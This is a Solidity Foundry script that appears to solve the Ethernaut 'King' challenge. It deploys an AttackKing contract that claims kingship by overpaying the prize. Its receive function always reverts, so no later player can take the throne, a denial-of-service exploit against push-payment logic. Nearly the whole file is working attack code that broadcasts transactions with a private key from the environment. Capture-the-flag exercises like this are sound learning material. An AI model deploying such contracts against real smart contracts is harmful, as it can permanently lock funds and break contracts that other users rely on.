// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import {Script} from "forge-std/Script.sol";
import "forge-std/console.sol";
import {King} from "../src/King.sol";

contract AttackKing {
    King public kingInstance;
    
    constructor(address _kingAddress) {
        kingInstance = King(payable(_kingAddress));
    }

    function attack() external payable {
        require(msg.value > kingInstance.prize(), "Not enough Ether sent");
        (bool success, ) = address(kingInstance).call{value: msg.value}("");
        require(success, "Attack failed");
    }
    
    // Add receive function to prevent becoming king
    receive() external payable {
        revert("you cannot become the king after me !");
    }
}

contract KingSolution is Script {
    address public constant KING_ADDRESS = 0x8fb47b3cCc0C2c194A2c51dBd62f37d59639FC21;
    
    function run() public {

        console.log("old King Address:",  King(payable(KING_ADDRESS))._king());

        vm.startBroadcast(vm.envUint("PRIVATE_KEY"));
        
        AttackKing attackKing = new AttackKing(KING_ADDRESS);
        
        uint256 currentPrize = King(payable(KING_ADDRESS)).prize();
        console.log("Current Prize:", currentPrize);
        
        attackKing.attack{value: currentPrize + 0.001 ether}();
        
        vm.stopBroadcast();
        
        address currentKing = King(payable(KING_ADDRESS))._king();
        console.log("New King:", currentKing);
    }
}